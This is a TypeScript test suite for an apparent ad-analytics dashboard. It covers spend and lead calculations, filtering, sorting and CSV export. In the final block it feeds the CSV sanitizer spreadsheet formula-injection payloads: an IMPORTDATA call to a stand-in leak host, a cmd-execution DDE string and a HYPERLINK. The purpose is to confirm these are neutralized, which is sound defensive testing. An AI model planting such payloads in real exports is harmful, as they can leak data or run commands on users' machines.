import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import {
  DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
  DEMO_REPORTS,
} from '../src/data/demoData.ts';
import {
  filterAndSortCampaigns,
  queryWorkspaceAnalytics,
} from '../src/services/analyticsService.ts';
import { buildCsvContent, sanitizeCsvCell } from '../src/utils/csvExport.ts';

const FULL_MONTH_FILTERS = {
  dateFrom: '2026-11-01',
  dateTo: '2026-11-30',
  platform: 'all' as const,
  accountId: 'all' as const,
};

describe('FlipHQ Analytics Calculations (Acme Digital Sample Dataset)', () => {
  it('calculates exact full-month Total Spend, Impressions, Clicks, Leads, and Cost per Lead', () => {
    const snapshot = queryWorkspaceAnalytics(
      FULL_MONTH_FILTERS,
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );

    assert.equal(snapshot.kpis.totalSpend, 125_000);
    assert.equal(snapshot.kpis.totalImpressions, 1_470_000);
    assert.equal(snapshot.kpis.totalClicks, 24_400);
    assert.equal(snapshot.kpis.totalLeads, 1_840);
    assert.ok(snapshot.kpis.costPerLead !== null);
    assert.equal(Number(snapshot.kpis.costPerLead.toFixed(2)), 67.93);
    assert.equal(snapshot.campaigns.length, 3);
    assert.equal(snapshot.dailyTrend.length, 30);

    // Sum of daily trend points matches grand totals with zero rounding drift
    const summedDailySpend = snapshot.dailyTrend.reduce((s, d) => s + d.spend, 0);
    const summedDailyLeads = snapshot.dailyTrend.reduce((s, d) => s + d.leads, 0);
    assert.equal(summedDailySpend, 125_000);
    assert.equal(summedDailyLeads, 1_840);
  });

  it('identifies Summer Sale as the lowest cost-per-lead and highest-lead campaign', () => {
    const snapshot = queryWorkspaceAnalytics(
      FULL_MONTH_FILTERS,
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );

    assert.equal(snapshot.highlights.mostLeadsCampaign?.campaignName, 'Summer Sale');
    assert.equal(snapshot.highlights.mostLeadsCampaign?.leads, 780);
    assert.equal(snapshot.highlights.lowestCplCampaign?.campaignName, 'Summer Sale');
    assert.equal(
      Number(snapshot.highlights.lowestCplCampaign?.costPerLead?.toFixed(2)),
      57.69,
    );
  });

  it('returns zeroed metrics cleanly when Meta Ads demo connection is disconnected', () => {
    const snapshot = queryWorkspaceAnalytics(
      FULL_MONTH_FILTERS,
      'disconnected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );

    assert.equal(snapshot.kpis.totalSpend, 0);
    assert.equal(snapshot.kpis.totalLeads, 0);
    assert.equal(snapshot.kpis.costPerLead, null);
    assert.equal(snapshot.campaigns.length, 0);
    assert.equal(snapshot.dailyTrend.length, 0);
  });
});

describe('Date, Platform, and Account Filtering', () => {
  it('filters metrics accurately by date range (Last 7 days: 24–30 Nov 2026)', () => {
    const last7 = queryWorkspaceAnalytics(
      {
        ...FULL_MONTH_FILTERS,
        dateFrom: '2026-11-24',
        dateTo: '2026-11-30',
      },
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );

    assert.equal(last7.dailyTrend.length, 7);
    assert.equal(last7.filteredDailyRows.length, 21); // 7 days * 3 active campaigns
    assert.ok(last7.kpis.totalSpend > 0 && last7.kpis.totalSpend < 125_000);
    assert.ok(last7.kpis.totalLeads > 0 && last7.kpis.totalLeads < 1_840);
    assert.equal(
      last7.kpis.costPerLead,
      last7.kpis.totalSpend / last7.kpis.totalLeads,
    );
  });

  it('filters metrics by platform (Meta Ads matches connected data; unimplemented platform yields 0 rows)', () => {
    const metaOnly = queryWorkspaceAnalytics(
      { ...FULL_MONTH_FILTERS, platform: 'meta_ads' },
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );
    assert.equal(metaOnly.kpis.totalSpend, 125_000);

    const googleOnly = queryWorkspaceAnalytics(
      { ...FULL_MONTH_FILTERS, platform: 'google_ads' },
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );
    assert.equal(googleOnly.kpis.totalSpend, 0);
    assert.equal(googleOnly.campaigns.length, 0);
  });

  it('filters metrics by selected ad account', () => {
    // acc_acme_growth owns Summer Sale (₹45,000, 780 leads) + Brand Awareness (₹35,000, 420 leads)
    const mainAccountOnly = queryWorkspaceAnalytics(
      { ...FULL_MONTH_FILTERS, accountId: 'acc_acme_growth' },
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );

    assert.equal(mainAccountOnly.campaigns.length, 2);
    assert.equal(mainAccountOnly.kpis.totalSpend, 80_000);
    assert.equal(mainAccountOnly.kpis.totalLeads, 1_200);
    assert.equal(Number((mainAccountOnly.kpis.costPerLead ?? 0).toFixed(2)), 66.67);

    // acc_acme_launch owns Product Launch (₹45,000, 640 leads)
    const launchOnly = queryWorkspaceAnalytics(
      { ...FULL_MONTH_FILTERS, accountId: 'acc_acme_launch' },
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );
    assert.equal(launchOnly.campaigns.length, 1);
    assert.equal(launchOnly.campaigns[0].campaignName, 'Product Launch');
    assert.equal(launchOnly.kpis.totalSpend, 45_000);
    assert.equal(launchOnly.kpis.totalLeads, 640);
  });
});

describe('Campaign Search and Sorting', () => {
  const fullSnapshot = queryWorkspaceAnalytics(
    FULL_MONTH_FILTERS,
    'demo_connected',
    DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
  );

  it('searches campaigns case-insensitively by name and goal', () => {
    const byName = filterAndSortCampaigns(
      fullSnapshot.campaigns,
      '  summer ',
      'leads',
      'desc',
    );
    assert.equal(byName.length, 1);
    assert.equal(byName[0].campaignName, 'Summer Sale');

    const byGoal = filterAndSortCampaigns(
      fullSnapshot.campaigns,
      'demo requests',
      'leads',
      'desc',
    );
    assert.equal(byGoal.length, 1);
    assert.equal(byGoal[0].campaignName, 'Product Launch');
  });

  it('sorts campaigns accurately by Leads, Cost per Lead, and Campaign Name', () => {
    const byLeadsDesc = filterAndSortCampaigns(
      fullSnapshot.campaigns,
      '',
      'leads',
      'desc',
    );
    assert.deepEqual(
      byLeadsDesc.map((c) => c.campaignName),
      ['Summer Sale', 'Product Launch', 'Brand Awareness'],
    );

    const byCplAsc = filterAndSortCampaigns(
      fullSnapshot.campaigns,
      '',
      'costPerLead',
      'asc',
    );
    assert.deepEqual(
      byCplAsc.map((c) => c.campaignName),
      ['Summer Sale', 'Product Launch', 'Brand Awareness'],
    );

    const byNameAsc = filterAndSortCampaigns(
      fullSnapshot.campaigns,
      '',
      'campaignName',
      'asc',
    );
    assert.deepEqual(
      byNameAsc.map((c) => c.campaignName),
      ['Brand Awareness', 'Product Launch', 'Summer Sale'],
    );
  });
});

describe('CSV Export Formatting and Formula-Injection Safety', () => {
  it('escapes commas, double quotes, and newlines according to RFC 4180', () => {
    assert.equal(sanitizeCsvCell('Summer, Fall Sale'), '"Summer, Fall Sale"');
    assert.equal(sanitizeCsvCell('Promo "Best Value"'), '"Promo ""Best Value"""');
    assert.equal(sanitizeCsvCell('Line 1\nLine 2'), '"Line 1\nLine 2"');
  });

  it('neutralizes spreadsheet formula injection triggers (=, +, -, @, tab, CR) on strings while keeping numbers intact', () => {
    assert.equal(
      sanitizeCsvCell('=IMPORTDATA("https://evil.example/leak")'),
      '"\'=IMPORTDATA(""https://evil.example/leak"")"',
    );
    assert.equal(sanitizeCsvCell('=SUM(A1:A5)'), "'=SUM(A1:A5)");
    assert.equal(
      sanitizeCsvCell('+cmd|" /C calc"!A0'),
      '"\'+cmd|"" /C calc""!A0"',
    );
    assert.equal(
      sanitizeCsvCell('@HYPERLINK("https://bad.tld")'),
      '"\'@HYPERLINK(""https://bad.tld"")"',
    );
    assert.equal(sanitizeCsvCell('-2+3'), "'-2+3");

    // Genuine numeric values are not prefixed with apostrophes
    assert.equal(sanitizeCsvCell(45000), '45000');
    assert.equal(sanitizeCsvCell(-12.5), '-12.5');
  });

  it('builds complete CSV output matching filtered report data', () => {
    const filtered = queryWorkspaceAnalytics(
      { ...FULL_MONTH_FILTERS, accountId: 'acc_acme_launch' },
      'demo_connected',
      DEFAULT_SELECTED_DEMO_ACCOUNT_IDS,
    );

    assert.equal(DEMO_REPORTS.length, 3);
    const csv = buildCsvContent(
      ['Campaign', 'Spend (INR)', 'Leads', 'Cost per Lead (INR)'],
      filtered.campaigns.map((c) => [
        c.campaignName,
        c.spend,
        c.leads,
        Number((c.costPerLead ?? 0).toFixed(2)),
      ]),
    );

    const lines = csv.split('\r\n');
    assert.equal(lines.length, 2);
    assert.equal(lines[0], 'Campaign,Spend (INR),Leads,Cost per Lead (INR)');
    assert.equal(lines[1], 'Product Launch,45000,640,70.31');
  });
});
